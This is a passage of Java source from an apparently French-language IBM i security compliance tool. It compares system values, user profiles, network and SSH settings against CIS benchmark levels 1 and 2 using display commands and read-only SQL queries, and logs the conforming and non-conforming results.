        cisSet("5.1.1.26", "QPWDRULES",  "*ALLCRTCHG *DGTLMTAJC *DGTLMTFST *DGTLMTLST *LMTPRFNAME *MAXLEN10 *MINLEN8 *REQANY3 *SPCCHRLMTAJC *SPCCHRLMTFST *SPCCHRLMTLST"),
        cisEq("5.1.1.28", "QRMTIPL",     "0"),
        cisEq("5.1.1.29", "QRMTSIGN",    "*VERIFY"),
        cisEq("5.1.1.30", "QRMTSRVATR",  "0"),
        cisEq("5.1.1.31", "QSCANFS",     "*ROOTOPNUD"),
        cisSet("5.1.1.32", "QSCANFSCTL", "*ERRFAIL *NOWRTUPG"),
        cisEq("5.1.1.33", "QSECURITY",   "40"),
        cisEq("5.1.1.34", "QSHRMEMCTL",  "1"),
        cisInfo("5.1.1.35", "QSSLCSL"),
        cisEq("5.1.1.36", "QSSLCSLCTL",  "*OPSYS"),
        cisEq("5.1.1.37", "QSSLPCL",     "*OPSYS"),
        cisInfo("5.1.1.38", "QSYSLIBL"),
        cisEq("5.1.1.39", "QUSEADPAUT",  "QUSEADPAUT"),
        cisEq("5.1.1.40", "QVFYOBJRST",  "3"),
        // Hors CIS : conservé de l'ancienne version
        cisInfo("hors CIS", "QSTRUPPGM")
    };

    // 5.1.2 (Level 2) : valeurs plus strictes que le L1 pour plusieurs variables.
    // L1 et L2 sont des cibles alternatives : sur un système L2, les contrôles L1 dont la valeur
    // diffère apparaissent en écart, et réciproquement.
    private static final CisSysValCheck[] CIS_L2_SYSVALS = {
        cisEq("5.1.2.1",  "QALWOBJRST",  "*NONE"),
        cisEq("5.1.2.2",  "QALWUSRDMN",  "QTEMP"),
        cisSet("5.1.2.3", "QAUDCTL",     "*OBJAUD *AUDLVL"),
        cisEq("5.1.2.4",  "QAUDENDACN",  "*PWRDWNSYS"),
        cisEq("5.1.2.5",  "QAUDFRCLVL",  "1"),
        cisEq("5.1.2.6",  "QAUTOVRT",    "0"),
        cisEq("5.1.2.7",  "QCRTAUT",     "*EXCLUDE"),
        cisEq("5.1.2.8",  "QCRTOBJAUD",  "*ALL"),
        cisEq("5.1.2.9",  "QDSCJOBITV",  "15"),
        cisEq("5.1.2.10", "QFRCCVNRST",  "7"),
        cisEq("5.1.2.11", "QINACTITV",   "15"),
        cisEq("5.1.2.12", "QINACTMSGQ",  "*ENDJOB"),
        cisEq("5.1.2.13", "QLMTDEVSSN",  "1"),
        cisEq("5.1.2.14", "QLMTSECOFR",  "1"),
        cisEq("5.1.2.15", "QMAXSGNACN",  "3"),
        cisEq("5.1.2.16", "QMAXSIGN",    "3"),
        cisEq("5.1.2.17", "QPWDCHGBLK",  "99"),
        cisEq("5.1.2.18", "QPWDEXPITV",  "365"),
        cisEq("5.1.2.19", "QPWDRQDDIF",  "1"),
        cisSet("5.1.2.20", "QPWDRULES",  "*ALLCRTCHG *LMTPRFNAME *MAXLEN128 *MINLEN14 *REQANY3"),
        // 5.1.2.21 : *REGFAC ou *NONE, ou un programme enregistré au point de sortie QIBM_QSY_VLD_PASSWRD (manuel)
        cisInfo("5.1.2.21", "QPWDVLDPGM"),
        cisEq("5.1.2.22", "QRMTSIGN",    "*FRCSIGNON"),
        cisEq("5.1.2.23", "QSECURITY",   "50"),
        cisEq("5.1.2.24", "QSHRMEMCTL",  "0"),
        cisEq("5.1.2.25", "QVFYOBJRST",  "5")
    };

    private static CisSysValCheck[] cisTousSysVals() {
        CisSysValCheck[] r = java.util.Arrays.copyOf(CIS_L1_SYSVALS, CIS_L1_SYSVALS.length + CIS_L2_SYSVALS.length);
        System.arraycopy(CIS_L2_SYSVALS, 0, r, CIS_L1_SYSVALS.length, CIS_L2_SYSVALS.length);
        return r;
    }

    private void auditSysVals() {
        if (system == null) return;
        log("--- CIS IBM i V7R5M0 v2.1.0 - 5.1.1 (Level 1) et 5.1.2 (Level 2) : Security system values ---");
        log("[i] L1 et L2 sont des cibles alternatives : les écarts sur les lignes L1 ou L2 sont attendus selon le niveau visé");
        int conformes = 0, nonConformes = 0, manuel = 0, erreurs = 0;
        for (CisSysValCheck c : cisTousSysVals()) {
            String actual;
            try {
                // 1. Exécution de la commande CL d'audit du benchmark
                CommandCall cc = new CommandCall(system);
                cc.setThreadSafe(false);
                if (!cc.run("DSPSYSVAL SYSVAL(" + c.sysVal + ")")) {
                    for (AS400Message m : cc.getMessageList()) log("[-] " + m.getText());
                }
                // 2. Lecture de la valeur courante pour la comparaison
                Object raw = new SystemValue(system, c.sysVal).getValue();
                if (raw instanceof Object[]) {
                    StringBuilder sb = new StringBuilder();
                    for (Object o : (Object[]) raw) sb.append(o).append(' ');
                    actual = sb.toString().trim();
                } else {
                    actual = String.valueOf(raw).trim();
                }
            } catch (Exception ex) {
                erreurs++;
                log("[-] CIS " + c.id + " " + c.sysVal + " : " + ex.getMessage());
                continue;
            }

            if (c.type == CIS_INFO) {
                manuel++;
                log("[i] CIS " + c.id + " " + c.sysVal + " = " + actual + " (vérification manuelle)");
                continue;
            }

            boolean ok;
            String attendu;
            if (c.type == CIS_RANGE) {
                attendu = c.min + " à " + c.max;
                try {
                    int v = Integer.parseInt(actual);
                    ok = v >= c.min && v <= c.max;
                } catch (NumberFormatException e) {
                    ok = false;
                }
            } else if (c.type == CIS_SET) {
                attendu = c.expected;
                java.util.Set<String> presentes = new java.util.HashSet<>(
                        java.util.Arrays.asList(actual.toUpperCase().split("\\s+")));
                ok = true;
                for (String t : c.expected.split("\\s+")) {
                    if (!presentes.contains(t)) { ok = false; break; }
                }
            } else {
                attendu = c.expected;
                ok = actual.equalsIgnoreCase(c.expected);
            }

            if (ok) {
                conformes++;
                log("[+] CIS " + c.id + " " + c.sysVal + " = " + actual + " (conforme)");
            } else {
                nonConformes++;
                log("[!] CIS " + c.id + " " + c.sysVal + " = " + actual + " (attendu : " + attendu + ")");
            }
        }
        log("[*] CIS 5.1.1 : " + conformes + " conformes, " + nonConformes + " non conformes, "
                + manuel + " à vérifier manuellement, " + erreurs + " erreurs");
        auditCisNetworkServices();
    }

    // --- CIS IBM i V7R5M0 v2.1.0, section 5.2 (Level 1) : Network services ---
    // NET_SQL      : requête SQL (JDBC) ; la première ligne doit contenir attendu ("COL=VAL,COL=VAL")
    // NET_SQL_VIDE : requête SQL ; conforme si aucune ligne n'est retournée
    // NET_CL       : commande CL exécutée (DSPCFGL...) ; résultat à vérifier manuellement
    // NET_MANUEL   : procédure manuelle du benchmark (F4, CALL...), rien n'est exécuté
    // NET_SQL_TOUTES : chaque ligne doit avoir GRP_LVL = GRP_IBMLVL, et le nombre de lignes = count
    // NET_SSH / NET_SSH_ANY : directive de sshd_config lue dans l'IFS (QSYS2.IFS_READ)
    //   attendu : valeur exacte, "<=N", "A..B" ; NET_SSH_ANY : une des directives "cle" présente
    private static final int NET_SQL = 0, NET_SQL_VIDE = 1, NET_CL = 2, NET_MANUEL = 3,
            NET_SQL_TOUTES = 4, NET_SSH = 5, NET_SSH_ANY = 6;

    private static final String SSHD_CONFIG = "/QOpenSys/QIBM/UserData/SC1/OpenSSH/etc/sshd_config";

    private static final class CisNetCheck {
        final String id, titre, cl, sql, attendu, cle;
        final int type;
        CisNetCheck(String id, String titre, int type, String cl, String sql, String attendu) {
            this(id, titre, type, cl, sql, attendu, null);
        }
        CisNetCheck(String id, String titre, int type, String cl, String sql, String attendu, String cle) {
            this.id = id; this.titre = titre; this.type = type;
            this.cl = cl; this.sql = sql; this.attendu = attendu; this.cle = cle;
        }
    }

    private static final String[] CIS_EXIT_POINT_PATTERNS = {
        "QIBM_QTMF%", "QIBM_QZRC_RMT%", "QIBM_QMF_MESSAGE%", "QIBM_QZDA%", "QIBM_QZRC%",
        "QIBM_QDB_OPEN%", "QIBM_QDB_CLOSE%", "QIBM_QZHQ_DATA_QUEUE%", "QIBM_QJO_DLT_JRNRCV%",
        "QIBM_QNPS_ENTRY%", "QIBM_QNPS_SPLF%", "QIBM_QPWFS_FILE_SERV%", "QIBM_QP0L_SCAN_CLOSE%",
        "QIBM_QP0L_SCAN_OPEN%", "QIBM_QRQ_SQL%", "QIBM_QSO_ACCEPT%", "QIBM_QSO_CONNECT%",
        "QIBM_QSO_LISTEN%", "QIBM_QTF_TRANSFER%", "QIBM_QTG_DEVINIT%", "QIBM_QTG_DEVTERM%",
        "QIBM_QTMX%", "QIBM_QTOD_SERVER_REQ%", "QIBM_QVP_PRINTERS%", "QIBM_QWC_PWRDWNSYS%",
        "QIBM_QZSC%", "QIBM_QZSO_SIGNONSRV%"
    };

    private static String cisExitPointSql() {
        StringBuilder filtre = new StringBuilder();
        for (String p : CIS_EXIT_POINT_PATTERNS) {
            if (filtre.length() > 0) filtre.append(" OR ");
            filtre.append("T01.EXIT_NAME LIKE '").append(p).append("'");
        }
        // Point d'exit listé sans aucun programme enregistré (T02.NUMBER NULL) = non conforme
        return "SELECT T01.EXIT_NAME, T01.EXIT_FMT, T01.REGISTERED FROM QSYS2.EXIT_POINT T01 "
                + "LEFT OUTER JOIN QSYS2.EXIT_PGM T02 ON T01.EXIT_NAME = T02.EXIT_NAME "
                + "WHERE (" + filtre + ") AND T02.NUMBER IS NULL";
    }

    private static final String CIS_FUNCTION_USAGE_SQL = "SELECT FCNID, DFTUSG FROM QSYS2.FCN_INFO WHERE FCNID IN ("
            + "'QIBM_ACCESS_ALLOBJ_JOBLOG', 'QIBM_ACS_HTTP_PROXY', 'QIBM_ACS_HTTP_PROXY_OSPM', "
            + "'QIBM_ALLOBJ_TRACE_ANY_USER', 'QIBM_DB_DDMDRDA', 'QIBM_DB_ZDA', 'QIBM_DB_SECADM', "
            + "'QIBM_DB_SQLADM', 'QIBM_DB_SYSMON', 'QIBM_DIRSRV_ADMIN', 'QIBM_ENVVAR_SYS', "
            + "'QIBM_LIST_ALL_OBJS', 'QIBM_LIST_ALL_OBJS_SQL', 'QIBM_QSY_SYSTEM_CERT_STORE', "
            + "'QIBM_QYAS_SERVICE_DISKMGMT', 'QIBM_SERVICE_DISK_WATCHER', 'QIBM_SERVICE_DUMP', "
            + "'QIBM_SERVICE_JOB_WATCHER', 'QIBM_SERVICE_THREAD', 'QIBM_SERVICE_TRACE', "
            + "'QIBM_SERVICE_WATCH', 'QIBM_WATCH_ANY_JOB', 'QIBM_DB2_MIRROR') "
            + "AND DFTUSG <> 'DENIED' ORDER BY FCNID ASC";

    private static final String CIS_DDM_TCPIP_SQL = "SELECT "
            + "CASE WHEN LAND(DBXRSEC,X'E0') = X'00' THEN '*USRID' "
            + "WHEN LAND(DBXRSEC,X'E0') = X'20' THEN '*VLDONLY' "
            + "WHEN LAND(DBXRSEC,X'E0') = X'40' THEN '*USRIDPWD' "
            + "WHEN LAND(DBXRSEC,X'E0') = X'C0' THEN '*USRENCPWD' "
            + "WHEN LAND(DBXRSEC,X'E0') = X'80' THEN '*ENCUSRPWD' "
            + "WHEN LAND(DBXRSEC,X'E0') = X'A0' THEN '*KERBEROS' "
            + "ELSE '*UNKNOWN' END AS LOWAUT, "
            + "CASE WHEN LAND(DBTFLGS,X'01') = X'01' THEN '*AES' ELSE '*DES' END AS LOWENC "
            + "FROM QSYS/QADBXRDBD WHERE DBXRMTN = '*LOCAL'";

    // 5.2.4 (L2), 5.2.5/5.2.6 (NFS, L1/L2), 5.2.10/5.2.11 (CHGTELNA/CHGFTPA) : voir la procédure
    private static final CisNetCheck[] CIS_L1_NETWORK = {
        // 4 User profiles (L1) : SQL QSYS2.OBJ_PRIV / GROUPLIST / USER_INFO, CL PRTUSRPRF, reste manuel
        new CisNetCheck("4.1", "*USRPRF : *PUBLIC = *EXCLUDE (sauf QDBSHR, QDBSHRDO, QTMPLPD)", NET_SQL_VIDE, null,
                "SELECT SYS_ONAME, OBJTYPE, USER_NAME, OBJ_AUTH FROM QSYS2.OBJ_PRIV WHERE OBJTYPE = '*USRPRF' "
                        + "AND SYS_ONAME NOT IN ('QDBSHR', 'QDBSHRDO', 'QTMPLPD') "
                        + "AND USER_NAME = '*PUBLIC' AND OBJ_AUTH <> '*EXCLUDE'",
                "aucun profil *USRPRF autorisé pour *PUBLIC"),
        new CisNetCheck("4.2", "*USRPRF : pas d'autorisation privée (hors propriétaire, profils de groupe)", NET_SQL_VIDE, null,
                "SELECT T01.SYS_ONAME, T01.OBJTYPE, T01.USER_NAME, T01.OBJ_AUTH FROM QSYS2.OBJ_PRIV T01 "
                        + "LEFT OUTER JOIN QSYS2.GROUPLIST T02 ON T01.SYS_ONAME = T02.GROUPNAME "
                        + "WHERE T01.OBJTYPE = '*USRPRF' AND T01.SYS_ONAME <> T01.USER_NAME "
                        + "AND T01.USER_NAME <> T01.OWNER AND T01.USER_NAME <> '*PUBLIC' AND T02.USERNAME IS NULL "
                        + "AND T01.SYS_ONAME NOT IN ('QGATEQSNADS', 'QMQMQMQMADM', 'QMSFQTCP', "
                        + "'QSPLJOBQSPL', 'QTCPQMSF', 'QTMHHTTPQCLUSTER')",
                "aucune autorisation privée sur *USRPRF"),
        new CisNetCheck("4.2b", "*USRPRF de groupe : membres sans autorité au-delà de USER DEF", NET_SQL_VIDE, null,
                "SELECT T01.SYS_ONAME, T01.OBJTYPE, T01.USER_NAME, T01.OBJ_AUTH, T01.OBJEXIST, T01.OBJALTER, T01.OBJREF "
                        + "FROM QSYS2.OBJ_PRIV T01 LEFT OUTER JOIN QSYS2.GROUPLIST T02 ON T01.SYS_ONAME = T02.GROUPNAME "
                        + "WHERE T01.OBJTYPE = '*USRPRF' AND T01.SYS_ONAME <> T01.USER_NAME "
                        + "AND T01.USER_NAME <> T01.OWNER AND T01.USER_NAME <> '*PUBLIC' "
                        + "AND T01.USER_NAME = T02.USERNAME AND T01.OBJEXIST || T01.OBJALTER || T01.OBJREF <> 'NONONO'",
                "membres de groupe : USER DEF (OBJOPR, OBJMGT, READ, ADD, UPD, DLT) seulement, pas de *EXECUTE"),
        new CisNetCheck("4.3", "*USRPRF : propriétaire QSECOFR (QSYS pour IBM, exceptions QAUTPROF/QRDARS400/QTIVOLI)", NET_SQL_VIDE, null,
                "SELECT SYS_ONAME, OBJTYPE, OWNER FROM QSYS2.OBJ_PRIV WHERE OBJTYPE = '*USRPRF' "
                        + "AND USER_NAME = '*PUBLIC' AND OWNER NOT IN ('QSECOFR', 'QSYS') "
                        + "AND NOT (SYS_ONAME = 'QFAXMSF' AND OWNER = 'QAUTPROF') "
                        + "AND NOT (SYS_ONAME LIKE 'QRDARS400%' AND OWNER = 'QRDARS400') "
                        + "AND NOT (SYS_ONAME IN ('QTIVOLI', 'QTIVROOT', 'QTIVUSER') AND OWNER = 'QTIVOLI')",
                "propriétaires conformes"),
        new CisNetCheck("4.4", "Administrateurs : autorités spéciales (SPCAUT) au strict nécessaire", NET_CL,
                "PRTUSRPRF SELECT(*SPCAUT) SPCAUT(*ALL)", null,
                "spool QPSECUSR : seuls les administrateurs attendus ont des autorités spéciales (profils IBM exclus)"),
        new CisNetCheck("4.5", "Action auditing (AUDLVL *CMD) des administrateurs", NET_MANUEL, null, null,
                "DSPUSRPRF de chaque admin (TYPE(*BASIC)) : AUDLVL contient *CMD, sinon CHGUSRAUD AUDLVL(*CMD)"),
        new CisNetCheck("4.6", "Mots de passe par défaut (DFTPWD = YES)", NET_SQL_VIDE, null,
                "SELECT AUTHORIZATION_NAME, STATUS, DFTPWD, PWDEXP FROM QSYS2.USER_INFO WHERE DFTPWD = 'YES'",
                "aucun profil à mot de passe par défaut"),
        new CisNetCheck("4.7", "Profils inactifs depuis plus de 90 jours (actifs)", NET_SQL_VIDE, null,
                "SELECT AUTHORIZATION_NAME, STATUS, LASTUSED, TIMESTAMP FROM QSYS2.USER_INFO "
                        + "WHERE AUTHORIZATION_NAME NOT LIKE 'Q%' AND STATUS = '*ENABLED' "
                        + "AND TIMESTAMP <= CURRENT DATE - 90 DAYS "
                        + "AND (LASTUSED IS NULL OR LASTUSED <= CURRENT DATE - 90 DAYS)",
                "aucun profil activé inactif depuis 90 jours"),
        new CisNetCheck("4.8", "Profils à mot de passe non expirant (PWDEXPITV = *NOMAX)", NET_SQL_VIDE, null,
                "SELECT AUTHORIZATION_NAME, STATUS, PWDEXPITV, LASTUSED FROM QSYS2.USER_INFO "
                        + "WHERE PWDEXPITV = -1 AND NO_PASSWORD_INDICATOR = 'NO'",
                "aucun profil interactif en *NOMAX (comptes de service à exclure à la main)"),
        new CisNetCheck("4.9", "Profils avec accès ligne de commande (LMTCPB <> *YES)", NET_SQL_VIDE, null,
                "SELECT AUTHORIZATION_NAME, STATUS, LIMIT_CAPABILITIES, SPECIAL_AUTHORITIES FROM QSYS2.USER_INFO "
                        + "WHERE LIMIT_CAPABILITIES <> '*YES' AND AUTHORIZATION_NAME NOT LIKE 'Q%'",
                "profils limités à *YES (administrateurs à revoir à la main)"),
        new CisNetCheck("4.10", "Profils IBM : valeurs modifiées par rapport aux défauts", NET_SQL_VIDE, null,
                "SELECT AUTHORIZATION_NAME, NO_PASSWORD_INDICATOR, STATUS, USER_CLASS_NAME, INITIAL_PROGRAM_NAME, "
                        + "LIMIT_CAPABILITIES, SPECIAL_AUTHORITIES FROM QSYS2.USER_INFO "
                        + "WHERE AUTHORIZATION_NAME LIKE 'Q%' AND AUTHORIZATION_NAME <> 'QSECOFR' "
                        + "AND (NO_PASSWORD_INDICATOR = 'NO' OR STATUS = '*DISABLED' OR USER_CLASS_NAME <> '*USER' "
                        + "OR INITIAL_PROGRAM_NAME <> '*NONE' OR LIMIT_CAPABILITIES <> '*NO' "
                        + "OR SPECIAL_AUTHORITIES <> '*NONE')",
                "profils IBM aux valeurs par défaut (QSECOFR exclu : mot de passe obligatoire)"),
        new CisNetCheck("4.10b", "Profils IBM utilisés comme profils de groupe", NET_SQL_VIDE, null,
                "SELECT T01.GROUPNAME, T01.USERNAME FROM QSYS2.GROUPLIST T01 INNER JOIN QSYS2.USER_INFO T02 "
                        + "ON T01.GROUPNAME = T02.AUTHORIZATION_NAME WHERE T02.AUTHORIZATION_NAME LIKE 'Q%' "
                        + "AND T02.AUTHORIZATION_NAME NOT IN ('QBRMS', 'QMQMADM', 'QONDADM', 'QRDARS400', 'QRDARSADM', 'QWQADMIN')",
                "aucun profil IBM de groupe hors exceptions"),
        new CisNetCheck("4.11", "Profils de groupe sans mot de passe", NET_SQL_VIDE, null,
                "SELECT DISTINCT T01.GROUPNAME FROM QSYS2.GROUPLIST T01 INNER JOIN QSYS2.USER_INFO T02 "
                        + "ON T01.GROUPNAME = T02.AUTHORIZATION_NAME WHERE T02.NO_PASSWORD_INDICATOR = 'NO'",
                "profils de groupe avec PASSWORD(*NONE)"),
        new CisNetCheck("4.12", "MFA (authentification multifacteur)", NET_MANUEL, null, null,
                "solution MFA (fournisseur ou in-house) en place, à documenter par le métier"),

        // 5.2 DDM / réseau
        new CisNetCheck("5.2.4", "DDM TCP/IP Attributes (L2)", NET_SQL, null,
                CIS_DDM_TCPIP_SQL, "LOWAUT=*ENCUSRPWD,LOWENC=*AES"),
        new CisNetCheck("5.2.1", "JOBACN (Network Job Action)", NET_SQL, null,
                "SELECT JOB_ACTION FROM QSYS2.NET_ATTR", "JOB_ACTION=*REJECT"),
        new CisNetCheck("5.2.2", "DDM Remote Configuration List (SNA) - SECURELOC", NET_CL,
                "DSPCFGL CFGL(QAPPNRMT)", null, "Secure Loc = *VFYENCPWD (QAPPNRMT absent = non concerné)"),
        new CisNetCheck("5.2.3", "DDM TCP/IP Attributes (L1)", NET_SQL, null,
                CIS_DDM_TCPIP_SQL, "LOWAUT=*USRENCPWD,LOWENC=*AES"),
        new CisNetCheck("5.2.7", "Exit Points (points de sortie sans programme)", NET_SQL_VIDE, null,
                cisExitPointSql(), "aucun point de sortie sans programme"),
        new CisNetCheck("5.2.8", "Function Usage (fonctions ALLOWED)", NET_SQL_VIDE, null,
                CIS_FUNCTION_USAGE_SQL, "aucune fonction ALLOWED"),
        new CisNetCheck("5.2.5", "NFS Shares (ANON=-1)", NET_MANUEL, null, null,
                "CALL QZNFRTVE puis vérifier ANON=4294967295(*NONE) sur chaque export"),
        new CisNetCheck("5.2.6", "NFS Shares (L2) : NFSv4 + RPCSEC_GSS Kerberos, ou NFS désactivé", NET_MANUEL, null, null,
                "CALL QZNFRTVE puis vérifier VERS=4, SEC=KRB5 sur chaque export"),
        new CisNetCheck("5.2.9", "Intrusion Detection", NET_MANUEL, null, null,
                "revue des politiques IDS avec l'équipe sécurité réseau"),
        new CisNetCheck("5.2.10", "Telnet - ALWSSL", NET_MANUEL, null, null,
                "CHGTELNA + F4 : Allow Secure Socket Layer = *ONLY"),
        new CisNetCheck("5.2.11", "FTP - ALWSSL", NET_MANUEL, null, null,
                "CHGFTPA + F4 : Allow Secure Socket Layer = *ONLY"),
        new CisNetCheck("5.2.12", "SMTP Mail Relay", NET_MANUEL, null, null,
                "CHGSMTPA : ALWRLY(*NONE) et ALWAUTH non *RELAY/*LCLRLY"),
        new CisNetCheck("5.2.13", "SNMP Access", NET_MANUEL, null, null,
                "CHGSNMPA : ALWSNMPV3(*V3ONLY)"),

        // 5.3 IBM i NetServer
        // 5.3.1 Guest profile (*NONE), 5.3.3 SMB signing (MSGAUT *REQUIRED), 5.3.4 SMB flags (0000000000000100),
        // 5.3.6 Browse interval (L2), 5.3.7 Malware (IFS) : lecture via GO NETS / QZLSMAINT, pas de readback headless
        new CisNetCheck("5.3.1", "NetServer Guest Profile = *NONE (GO NETS)", NET_MANUEL, null, null,
                "GUESTPRF = *NONE"),
        new CisNetCheck("5.3.3", "NetServer SMB Signing = *REQUIRED (GO NETS)", NET_MANUEL, null, null,
                "MSGAUT = *REQUIRED"),
        new CisNetCheck("5.3.4", "NetServer SMBv2 (flags QPCSMPRT)", NET_MANUEL, null, null,
                "CALL QZLSMAINT PARM('40' '0') puis flags = 0000000000000100"),
        new CisNetCheck("5.3.5a", "NetServer Shares : aucun partage sur la racine /", NET_SQL_VIDE, null,
                "SELECT SHARE FROM QSYS2.SHARE_INFO WHERE SHARE_TYPE = 'FILE' AND CAST(PATH_NAME AS VARCHAR(500)) = '/'",
                "aucun partage sur /"),
        new CisNetCheck("5.3.5b", "QPWFSERVER : *PUBLIC = *EXCLUDE", NET_SQL, null,
                "SELECT AUTL, USER_NAME, OBJ_AUTH FROM QSYS2.AUTL_USERS WHERE AUTL = 'QPWFSERVER' AND USER_NAME = '*PUBLIC'",
                "OBJ_AUTH=*EXCLUDE"),
        new CisNetCheck("5.3.6", "NetServer Browse Interval = 0 (L2, GO NETS)", NET_MANUEL, null, null,
                "BROWSEITV = *NONE (0)"),
        new CisNetCheck("5.3.7", "Malware Defenses (IFS)", NET_MANUEL, null, null,
                "évaluation antivirus / QSCANFS / QSCANFSCTL"),

        // 5.4 SSH : directives de /QOpenSys/QIBM/UserData/SC1/OpenSSH/etc/sshd_config (lues via QSYS2.IFS_READ)
        new CisNetCheck("5.4.1", "SSH server protocol 2", NET_SSH, null, null, "2", "Protocol"),
        new CisNetCheck("5.4.2", "SSH banner", NET_SSH, null, null,
                "/QOpenSys/QIBM/UserData/SC1/OpenSSH/etc/ssh_banner", "Banner"),
        new CisNetCheck("5.4.3", "SSH HostbasedAuthentication = no", NET_SSH, null, null, "no", "HostbasedAuthentication"),
        new CisNetCheck("5.4.4", "SSH UsePrivilegeSeparation = yes (obsolète depuis OpenSSH 7.5)", NET_SSH, null, null,
                "yes", "UsePrivilegeSeparation"),
        new CisNetCheck("5.4.5", "SSH MaxAuthTries <= 4", NET_SSH, null, null, "<=4", "MaxAuthTries"),
        new CisNetCheck("5.4.6a", "SSH ClientAliveCountMax = 0", NET_SSH, null, null, "0", "ClientAliveCountMax"),
        new CisNetCheck("5.4.6b", "SSH ClientAliveInterval entre 1 et 300", NET_SSH, null, null, "1..300", "ClientAliveInterval"),
        new CisNetCheck("5.4.7", "SSH Ciphers = aes256-ctr,aes192-ctr,aes128-ctr", NET_SSH, null, null,
                "aes256-ctr,aes192-ctr,aes128-ctr", "Ciphers"),
        new CisNetCheck("5.4.8", "SSH AllowUsers/AllowGroups/DenyUsers/DenyGroups (au moins un)", NET_SSH_ANY, null, null,
                "une directive présente", "AllowUsers|AllowGroups|DenyUsers|DenyGroups"),

        // 5.5 Patch management : PTF groups courants
        new CisNetCheck("5.5.1", "PTF groups SF99958/SF99955/SF99952/SF99959 au niveau courant", NET_SQL_TOUTES, null,
                "SELECT GRP_ID, GRP_CRNCY, GRP_LVL, GRP_IBMLVL FROM SYSTOOLS.GRPPTFCUR "
                        + "WHERE GRP_ID IN ('SF99958', 'SF99955', 'SF99952', 'SF99959')",
                "GRP_LVL=GRP_IBMLVL;count=4"),

        // 5.6 SST : DSPSSTSECA (écran interactif), vérification manuelle
        new CisNetCheck("5.6.1", "SST password expiration interval = 365", NET_MANUEL, null, null,
                "DSPSSTSECA : PWDEXPITV = 365"),
        new CisNetCheck("5.6.2", "SST maximum sign-on attempts = 5", NET_MANUEL, null, null,
                "DSPSSTSECA : MAXSGN = 5"),
        new CisNetCheck("5.6.3", "SST duplicate password control = 18", NET_MANUEL, null, null,
                "DSPSSTSECA : DUPPWDCTL = 18"),
        new CisNetCheck("5.6.4", "SST password level = 3", NET_MANUEL, null, null,
                "DSPSSTSECA : SSTPWDLVL = 3"),
        new CisNetCheck("5.6.5", "SST allow add of digital certificates = *NO", NET_MANUEL, null, null,
                "DSPSSTSECA : ADDDIGCERT = *NO"),
        new CisNetCheck("5.6.6", "SST IDs et privilèges (DSPSSTUSR)", NET_MANUEL, null, null,
                "pas de compte SST partagé ni IBM par défaut actif, moindre privilège"),
        new CisNetCheck("5.6.7", "SST allow change of security related system values = *NO", NET_MANUEL, null, null,
                "DSPSSTSECA : SECSYSVAL = *NO"),
        new CisNetCheck("5.6.8", "SST password rules", NET_MANUEL, null, null,
                "DSPSSTSECA : règles conformes au benchmark (CHGSSTSECA PWDRULES)"),
        new CisNetCheck("5.6.9", "SST add/remove password exit programs = *NO", NET_MANUEL, null, null,
                "DSPSSTSECA : PWDEXITPGM = *NO"),

        // 6 QSECOFR
        new CisNetCheck("6.1", "QSECOFR STATUS = *DISABLED", NET_SQL, "DSPUSRPRF USRPRF(QSECOFR)",
                "SELECT STATUS FROM QSYS2.USER_INFO WHERE AUTHORIZATION_NAME = 'QSECOFR'", "STATUS=*DISABLED"),
        new CisNetCheck("6.2", "QSECOFR n'est pas un profil de groupe", NET_SQL_VIDE, "DSPUSRPRF USRPRF(QSECOFR) TYPE(*GRPMBR)",
                "SELECT GROUP_PROFILE_NAME FROM QSYS2.GROUP_PROFILE_ENTRIES WHERE GROUP_PROFILE_NAME = 'QSECOFR'",
                "QSECOFR sans membres")
    };

    private void auditCisNetworkServices() {
        if (system == null) return;
        log("--- CIS IBM i V7R5M0 v2.1.0 - 4 à 6 (Level 1 et 2) : profils, réseau, PTF, SSH, QSECOFR ---");
        int conformes = 0, nonConformes = 0, manuel = 0, erreurs = 0;
        Connection conn = null;
        try {
            conn = new AS400JDBCDriver().connect(system);
        } catch (Exception ex) {
            log("[-] Connexion JDBC impossible : " + ex.getMessage());
        }
        java.util.List<String> sshd = (conn == null) ? null : lireSshdConfig(conn);
        for (CisNetCheck c : CIS_L1_NETWORK) {
            try {
                // Commande CL d'audit du benchmark, exécutée avant la vérification
                if (c.cl != null) {
                    CommandCall cc = new CommandCall(system);
                    cc.setThreadSafe(false);
                    if (!cc.run(c.cl)) {
                        for (AS400Message m : cc.getMessageList()) log("[-] " + m.getText());
                    }
                }
                if (c.type == NET_MANUEL) {
                    manuel++;
                    log("[i] CIS " + c.id + " " + c.titre + " : " + c.attendu + " (vérification manuelle)");
                    continue;
                }
                if (c.type == NET_CL) {
                    manuel++;
                    log("[i] CIS " + c.id + " " + c.titre + " : commande exécutée, attendu : " + c.attendu + " (vérification manuelle)");
                    continue;
                }
                if (c.type == NET_SSH || c.type == NET_SSH_ANY) {
                    if (sshd == null) throw new SQLException("lecture de sshd_config impossible");
                    String[] cles = c.cle.split("\\|");
                    String ligneTrouvee = null;
                    for (String ligne : sshd) {
                        String mot = ligne.split("\\s+", 2)[0];
                        for (String k : cles) {
                            if (mot.equalsIgnoreCase(k)) { ligneTrouvee = ligne; break; }
                        }
                        if (ligneTrouvee != null) break;
                    }
                    if (c.type == NET_SSH_ANY) {
                        if (ligneTrouvee != null) {
                            conformes++;
                            log("[+] CIS " + c.id + " " + c.titre + " : " + ligneTrouvee + " (conforme)");
                        } else {
                            nonConformes++;
                            log("[!] CIS " + c.id + " " + c.titre + " : aucune directive trouvée (attendu : " + c.attendu + ")");
                        }
                    } else {
                        String valeur = "(absent)";
                        if (ligneTrouvee != null) {
                            String[] mots = ligneTrouvee.split("\\s+", 2);
                            valeur = mots.length > 1 ? mots[1].trim() : "";
                        }
                        if (ligneTrouvee != null && cisValeurDans(valeur, c.attendu)) {
                            conformes++;
                            log("[+] CIS " + c.id + " " + c.titre + " : " + cles[0] + " = " + valeur + " (conforme)");
                        } else {
                            nonConformes++;
                            log("[!] CIS " + c.id + " " + c.titre + " : " + cles[0] + " = " + valeur + " (attendu : " + c.attendu + ")");
                        }
                    }
                    continue;
                }
                if (conn == null) throw new SQLException("connexion JDBC indisponible");
                try (Statement st = conn.createStatement(); ResultSet rs = st.executeQuery(c.sql)) {
                    if (c.type == NET_SQL_TOUTES) {
                        // attendu : "COL_A=COL_B;count=N" -> toutes les lignes égales, nombre de lignes = N
                        String[] parts = c.attendu.split(";");
                        String[] colonnes = parts[0].split("=", 2);
                        int attendusLignes = Integer.parseInt(parts[1].split("=", 2)[1]);
                        int lignes = 0, mauvaises = 0;
                        while (rs.next()) {
                            lignes++;
                            String a = rs.getString(colonnes[0]);
                            String b = rs.getString(colonnes[1]);
